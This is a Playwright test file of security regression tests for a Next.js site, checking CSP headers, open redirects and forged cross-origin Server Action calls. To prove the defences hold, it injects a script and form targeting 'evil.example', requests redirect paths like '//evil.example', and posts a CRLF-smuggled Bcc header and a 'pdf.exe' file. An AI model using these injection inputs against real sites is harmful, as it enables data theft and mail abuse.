import { get } from 'node:http';
import { type APIRequestContext, expect, type Page, test } from '@playwright/test';

// Regression tests for the findings in docs/security/threat-model.md (sections 5 and 7).
// Every test follows the same shape: positive control, attack attempt, state after the attempt.

const REQUIRED_CSP = [
  "default-src 'self'",
  "object-src 'none'",
  "base-uri 'self'",
  "form-action 'self'",
  "frame-ancestors 'none'",
];

async function sitemapPaths(request: APIRequestContext) {
  const xml = await (await request.get('/sitemap.xml')).text();
  return [...xml.matchAll(/<loc>([^<]+)<\/loc>/g)].map(([, loc = '']) => new URL(loc).pathname);
}

function parseCsp(header: string | undefined) {
  return new Map(
    (header ?? '')
      .split(';')
      .map((directive) => directive.trim().split(/\s+/))
      .filter(([name]) => name)
      .map(([name = '', ...sources]) => [name, sources]),
  );
}

// Collects CSP violations reported by the browser on the current page.
async function watchCspViolations(page: Page) {
  await page.evaluate(() => {
    const store: string[] = [];
    Object.assign(window, { __cspViolations: store });
    document.addEventListener('securitypolicyviolation', (event) => {
      store.push(`${event.effectiveDirective} ${event.blockedURI}`);
    });
  });
  return () =>
    page.evaluate(() => (window as unknown as { __cspViolations: string[] }).__cspViolations);
}

// Finding F1 (threat T6): the CSP had only frame-ancestors, so injected scripts, plugins,
// <base> and foreign form targets were not restricted.
test('every page, the 404 page and static assets carry the full baseline CSP', async ({
  request,
}) => {
  const paths =
    await test.step('Given the sitemap pages, the 404 page and a JS chunk', async () => {
      const pages = await sitemapPaths(request);
      const html = await (await request.get('/')).text();
      const chunk = html.match(/\/_next\/static\/[^"]+\.js/)?.[0];
      expect(chunk, 'home page references a JS chunk').toBeDefined();
      return [...pages, '/nie-istnieje/', chunk ?? '/'];
    });

  for (const path of paths) {
    await test.step(`Then ${path} has every required directive and no eval`, async () => {
      const response = await request.get(path);
      const headers = response.headers();
      const csp = headers['content-security-policy'];
      for (const directive of REQUIRED_CSP) expect.soft(csp, path).toContain(directive);
      expect.soft(parseCsp(csp).get('script-src') ?? [], path).not.toContain("'unsafe-eval'");
      expect.soft(headers['x-content-type-options'], path).toBe('nosniff');
      expect.soft(headers['strict-transport-security'], path).toContain('max-age=63072000');
    });
  }
});

test('the CSP blocks an injected foreign script and a foreign form target without breaking the page', async ({
  page,
}) => {
  const consoleErrors: string[] = [];
  page.on('console', (message) => {
    if (message.type() === 'error') consoleErrors.push(message.text());
  });

  const violations =
    await test.step('Given the home page is loaded (positive control)', async () => {
      await page.goto('/');
      await expect(page.getByRole('main')).toBeVisible();
      return watchCspViolations(page);
    });
  expect(await violations(), 'own scripts and styles pass the CSP').toEqual([]);

  await test.step('When an attacker injects a foreign script, an object and a form', async () => {
    await page.evaluate(() => {
      const script = document.createElement('script');
      script.src = 'https://evil.example/steal.js';
      document.body.append(script);
      const form = document.createElement('form');
      form.action = 'https://evil.example/collect';
      form.method = 'post';
      document.body.append(form);
      form.submit();
    });
  });

  await test.step('Then the browser blocks both and the page still works', async () => {
    await expect
      .poll(violations)
      .toEqual(
        expect.arrayContaining([
          expect.stringMatching(/^script-src-elem https:\/\/evil\.example/),
          expect.stringMatching(/^form-action https:\/\/evil\.example/),
        ]),
      );
    // The blocked form submission leaves a pending navigation, so read the DOM directly.
    expect(new URL(page.url()).hostname).toBe('localhost');
    expect(await page.evaluate(() => document.querySelector('main') !== null)).toBe(true);
    expect(consoleErrors.filter((text) => !text.includes('evil.example'))).toEqual([]);
  });
});

// Finding F2 (accepted, low): Next.js drops headers() on config and trailing-slash redirects
// (resolve-routes returns resHeaders: null). Marked as expected failure so CI stays green and
// flags the day the gap closes, for example after moving to a host that adds the headers.
test('redirect responses carry the security headers', async ({ request }) => {
  test.fail(true, 'Known Next.js limitation, see threat model F2');
  const response = await request.get('/oferta/toczenie-cnc/', { maxRedirects: 0 });
  expect(response.status()).toBe(308);
  expect(response.headers()['strict-transport-security']).toBeDefined();
});

// Playwright resolves '//host' against baseURL as a protocol-relative URL, so raw paths go through node:http.
function rawLocation(baseURL: string, path: string) {
  const { hostname, port } = new URL(baseURL);
  return new Promise<{ status: number; location: string | undefined }>((resolve, reject) => {
    get({ hostname, port, path }, (response) => {
      response.resume();
      resolve({ status: response.statusCode ?? 0, location: response.headers.location });
    }).on('error', reject);
  });
}

test('trailing-slash and config redirects never leave the site (no open redirect)', async ({
  request,
  baseURL,
}) => {
  await test.step('Given a legitimate redirect (positive control)', async () => {
    const response = await request.get('/oferta/toczenie-cnc/', { maxRedirects: 0 });
    expect(response.status()).toBe(308);
    expect(response.headers().location).toBe('/uslugi/toczenie-cnc/');
  });

  for (const path of ['//evil.example', '/\\evil.example', '/oferta//evil.example']) {
    await test.step(`When ${path} is requested, then the target stays on this origin`, async () => {
      const { status, location } = await rawLocation(baseURL ?? '', path);
      expect([308, 404], path).toContain(status);
      if (location) expect(new URL(location, 'http://site.test').host, path).toBe('site.test');
    });
  }
});

// Threats T5 and T2 guard: today no Server Action exists, so a forged action call with a file must be
// rejected before any handler runs. When E04 adds submitInquiry, this keeps cross-origin calls out.
test('a cross-origin multipart Server Action call is rejected and the site keeps serving', async ({
  request,
}) => {
  await test.step('Given the home page answers 200 (positive control)', async () => {
    expect((await request.get('/')).status()).toBe(200);
  });

  const paths = await sitemapPaths(request);
  for (const path of paths) {
    await test.step(`When a forged action with an EXE and CRLF headers hits ${path}`, async () => {
      const response = await request.post(path, {
        headers: {
          Origin: 'https://evil.example',
          'Next-Action': '7f0123456789abcdef0123456789abcdef01234567',
        },
        multipart: {
          email: 'victim@example.com\r\nBcc: list@example.com',
          message: 'spam',
          file: { name: 'rysunek.pdf.exe', mimeType: 'application/pdf', buffer: Buffer.from('MZ') },
        },
      });
      expect(response.status(), path).toBeGreaterThanOrEqual(400);
      expect(response.status(), path).toBeLessThan(500);
      expect(await response.text(), path).not.toMatch(/at \w+ \(|node_modules/);
    });
  }

  await test.step('Then the site still serves pages', async () => {
    expect((await request.get('/')).status()).toBe(200);
  });
});
